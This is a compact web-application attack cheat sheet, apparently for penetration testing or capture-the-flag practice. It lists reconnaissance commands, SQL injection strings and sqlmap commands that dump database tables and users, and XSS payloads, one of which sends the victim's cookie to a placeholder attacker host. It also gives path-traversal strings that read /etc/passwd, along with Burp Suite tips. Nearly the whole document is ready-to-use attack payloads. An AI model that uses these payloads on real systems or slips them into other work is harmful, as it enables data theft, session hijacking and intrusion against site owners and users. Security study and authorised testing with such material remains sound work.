# 🌐 Web Application Attacks Cheatsheet

## Reconnaissance
```bash
gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt
gobuster dns -d target.com -w /usr/share/wordlists/dns/subdomains.txt
nikto -h http://target
whatweb http://target
wafw00f http://target                    # WAF detection
```

## SQL Injection
```bash
# Detection
' OR 1=1--
' OR '1'='1
" OR "1"="1

# SQLMap
sqlmap -u "http://target/page?id=1" --dbs
sqlmap -u "http://target/page?id=1" -D dbname --tables
sqlmap -u "http://target/page?id=1" -D dbname -T users --dump
sqlmap -u "http://target" --forms --crawl=2 --level=5
```

## XSS
```html
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
"><script>document.location='http://ATTACKER/cookie?c='+document.cookie</script>
```

## LFI / Path Traversal
```bash
../../../etc/passwd
....//....//....//etc/passwd
%2e%2e%2fetc%2fpasswd           # URL encoded
php://filter/convert.base64-encode/resource=/etc/passwd
```

## Burp Suite Tips
```
- Intercept: Proxy → Intercept ON
- Repeater: Ctrl+R to send to repeater
- Intruder: Ctrl+I for brute force
- Decoder: Encode/decode payloads
- Scanner: Active scan for vulns
```
